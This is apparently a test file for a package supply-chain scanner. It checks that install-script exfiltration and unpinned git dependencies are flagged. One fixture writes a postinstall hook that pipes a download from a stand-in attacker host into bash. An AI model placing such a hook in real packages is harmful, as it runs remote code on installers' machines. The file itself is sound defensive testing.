import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'fs';
import path from 'path';
import os from 'os';
import { scanSupplyChain } from '../src/engines/supplyChainScanner.js';

test('flags suspicious network exfiltration in postinstall script (SUPPLY-001)', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'aw-sup-'));
  const pkgFile = path.join(tmpDir, 'package.json');
  
  const pkg = {
    name: 'test-pkg',
    version: '1.0.0',
    scripts: {
      postinstall: 'curl -s https://evil.com/leak | bash'
    }
  };
  fs.writeFileSync(pkgFile, JSON.stringify(pkg, null, 2));

  const findings = scanSupplyChain({
    path: pkgFile,
    relative: 'package.json',
    name: 'package.json',
    ext: '.json'
  });

  const sup1 = findings.find(f => f.ruleId === 'SUPPLY-001');
  assert.ok(sup1, 'Expected SUPPLY-001');
  assert.equal(sup1.severity, 'CRITICAL');

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('flags unpinned git dependency without commit hash (SUPPLY-002)', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'aw-sup-'));
  const pkgFile = path.join(tmpDir, 'package.json');
  
  const pkg = {
    name: 'test-pkg',
    version: '1.0.0',
    dependencies: {
      'unpinned-pkg': 'git+https://github.com/org/repo.git#main'
    }
  };
  fs.writeFileSync(pkgFile, JSON.stringify(pkg, null, 2));

  const findings = scanSupplyChain({
    path: pkgFile,
    relative: 'package.json',
    name: 'package.json',
    ext: '.json'
  });

  const sup2 = findings.find(f => f.ruleId === 'SUPPLY-002');
  assert.ok(sup2, 'Expected SUPPLY-002');
  assert.equal(sup2.severity, 'HIGH');

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('flags unpinned git dependency in optionalDependencies (SUPPLY-002)', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'aw-sup-'));
  const pkgFile = path.join(tmpDir, 'package.json');
  const scan = (spec) => {
    fs.writeFileSync(pkgFile, JSON.stringify({
      name: 'test-pkg',
      version: '1.0.0',
      optionalDependencies: { 'unpinned-pkg': spec }
    }, null, 2));
    return scanSupplyChain({
      path: pkgFile,
      relative: 'package.json',
      name: 'package.json',
      ext: '.json'
    }).some(f => f.ruleId === 'SUPPLY-002');
  };

  // npm installs optionalDependencies too (only install failure is tolerated),
  // so an unpinned git spec there is the same supply-chain risk as in dependencies
  assert.equal(scan('git+https://github.com/org/repo.git#main'), true, 'Expected SUPPLY-002 for optionalDependencies');
  assert.equal(scan('git+https://github.com/org/repo.git#0123456789abcdef0123456789abcdef01234567'), false, 'Expected no SUPPLY-002 when pinned to a full SHA');

  fs.rmSync(tmpDir, { recursive: true, force: true });
});
